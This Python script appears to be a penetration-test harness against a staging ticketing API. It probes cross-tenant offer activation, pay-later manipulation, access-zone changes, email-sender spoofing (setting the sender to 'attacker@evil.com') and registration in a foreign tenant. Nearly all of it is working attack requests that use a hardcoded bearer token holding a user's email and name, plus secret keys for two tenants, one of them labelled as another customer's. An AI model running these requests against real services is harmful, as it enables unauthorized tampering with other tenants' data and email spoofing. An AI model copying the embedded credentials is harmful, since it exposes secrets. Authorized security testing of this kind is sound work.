import requests
import json

JWT = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1ODE0MDQsImlhdCI6MTc3MDU3NzgwNCwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiIxNzIyMzEwMi0xZmQ4LTQzOTItODBhOS0xYzAyMzI1NDRkYTAiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJSRUZSRVNIX1RPS0VOIiwidHR5IjoiYXQiLCJlbWFpbCI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImVtYWlsX3ZlcmlmaWVkIjp0cnVlLCJwcmVmZXJyZWRfdXNlcm5hbWUiOiJnYXVjaGlpeUBpbnRpZ3JpdGkubWUiLCJyb2xlcyI6WyJkZWZhdWx0IHVzZXIgcm9sZSJdLCJhdXRoX3RpbWUiOjE3NzA1NzU5NjgsInNjb3BlIjoib3BlbmlkIG9mZmxpbmVfYWNjZXNzIiwiYXBwbGljYXRpb25JZCI6ImJkNDI3OWRhLTdlYTUtNDdkMC04MWVlLTgzZTk3MjliZDkxMSIsInRpZCI6IjRkZmIyMmQ2LTVhYzMtNDg5Mi1iZmYyLTZhZjY2NjA4ZmRlOCIsInNpZCI6IjZkMGIxNGY5LTI3MzktNGFmMC05MmJmLWE0ZDY1NzAyNDYwOSIsImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIiwicmVmcmVzaF90b2tlbiJdfQ.ViopOXQkV3Hjqlx74GuD0PsZkaTvjqPuIZFYyBxtD6U'
OWN_KEY = '0L9t62StCEGkIW5mOu8JvQ=='
OTHER_KEY = 'U4UZXl6SHESlNbYGxlKUFw=='  # amusementpark tenant
OFFER_ID = 287532
BASE = 'https://api.staging-enviso.io'

def h(key=OWN_KEY):
    return {
        'Authorization': f'Bearer {JWT}',
        'x-tenantsecretkey': key,
        'Content-Type': 'application/json',
        'Accept': 'application/json'
    }

vulns_found = []

print('=' * 70)
print('HIGH #1: OFFER ACTIVATION STATE MACHINE')
print('=' * 70)

# Get current state
r = requests.get(f'{BASE}/offercenterapi/v3/offers/{OFFER_ID}', headers=h())
print(f'Offer status: {r.status_code}')
if r.status_code == 200:
    d = r.json()
    print(f'  Name: {d.get("name", "?")} | Status: {d.get("status", "?")}')

# Activate with own key
r = requests.post(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/activate?enabledirectchannel=true', headers=h())
print(f'Activate (own key): {r.status_code}')

# Activate with FOREIGN key 
r = requests.post(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/activate?enabledirectchannel=true', headers=h(OTHER_KEY))
print(f'Activate (FOREIGN key): {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #1: Cross-tenant offer activation')
    print('  [!!!CRITICAL] Cross-tenant activation succeeded!')

print()
print('=' * 70)
print('HIGH #2: PAY-LATER MANIPULATION')
print('=' * 70)

r = requests.get(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/settings/paylater', headers=h())
print(f'Current paylater: {r.status_code}')
if r.status_code == 200:
    print(f'  {r.text[:200]}')

# Try dangerous settings - 0 days before event = no upfront payment
r = requests.put(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/settings/paylater', 
                headers=h(), json={'enabled': True, 'daysBeforeEvent': 0})
print(f'PUT paylater daysBeforeEvent=0: {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #2: Pay-later with 0 days (no upfront payment)')
    print(f'  [!] Modified: {r.text[:150]}')

# Cross-tenant attempt
r = requests.put(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/settings/paylater', 
                headers=h(OTHER_KEY), json={'enabled': False})
print(f'PUT paylater FOREIGN key: {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #2: Cross-tenant paylater modification')
    print('  [!!!CRITICAL] Cross-tenant paylater modification!')

print()
print('=' * 70)
print('HIGH #3: ACCESS ZONE MUTATION')
print('=' * 70)

r = requests.get(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/accesszones', headers=h())
print(f'Access zones: {r.status_code}')
if r.status_code == 200:
    print(f'  {r.text[:150]}')

# Cross-tenant access zone modification
r = requests.post(f'{BASE}/offercenterapi/v2/offers/{OFFER_ID}/accesszones', 
                 headers=h(OTHER_KEY), json={'accessZoneId': 'd9510282-3559-4f19-a038-ff0fc7f813f6'})
print(f'POST accesszones FOREIGN key: {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #3: Cross-tenant access zone modification')
    print('  [!!!CRITICAL] Cross-tenant access zone!')

# Try to create new access zone
r = requests.post(f'{BASE}/scanningapi/v1/accesszones', headers=h(), json={
    'name': 'TEST_ZONE',
    'description': 'Test'
})
print(f'POST scanningapi/accesszones: {r.status_code}')

print()
print('=' * 70)
print('HIGH #4: EMAIL SENDER SPOOFING')
print('=' * 70)

r = requests.get(f'{BASE}/notificationcenter/v1/settings/email-sender', headers=h())
print(f'Email sender GET: {r.status_code}')
if r.status_code == 200:
    print(f'  {r.text[:200]}')

# Try to modify email sender
r = requests.put(f'{BASE}/notificationcenter/v1/settings/email-sender', headers=h(), 
                json={'email': 'support@enviso.io', 'name': 'Enviso Support'})
print(f'PUT email-sender: {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #4: Email sender modification possible')
    print(f'  [!] Email sender modified!')

# Cross-tenant
r = requests.put(f'{BASE}/notificationcenter/v1/settings/email-sender', headers=h(OTHER_KEY), 
                json={'email': 'attacker@evil.com', 'name': 'Admin'})
print(f'PUT email-sender FOREIGN key: {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #4: Cross-tenant email sender spoofing')

print()
print('=' * 70)
print('HIGH #5: REGISTRATION BYPASS')
print('=' * 70)

# Try registration validation with injected tenant
r = requests.post(f'{BASE}/systemcenterapi/v1/registrations/validate', headers=h(), 
                 json={'email': 'test@attacker.com', 'tenantId': 1})
print(f'Registration validate (tenantId=1): {r.status_code}')
if r.status_code in [200, 201, 202]:
    print(f'  {r.text[:200]}')

# Try to register with different tenant context
r = requests.post(f'{BASE}/systemcenterapi/v1/registrations', headers=h(OTHER_KEY), json={
    'email': 'hijack@test.com',
    'firstName': 'Test',
    'lastName': 'Hijack'
})
print(f'POST registrations FOREIGN key: {r.status_code}')
if r.status_code in [200, 201, 202]:
    vulns_found.append('HIGH #5: Registration in foreign tenant context')

print()
print('=' * 70)
print('SUMMARY')
print('=' * 70)
if vulns_found:
    print(f'[!!!] {len(vulns_found)} VULNERABILITIES FOUND:')
    for v in vulns_found:
        print(f'  - {v}')
else:
    print('No HIGH vulnerabilities found in basic tests.')
    print('All cross-tenant mutations properly blocked.')
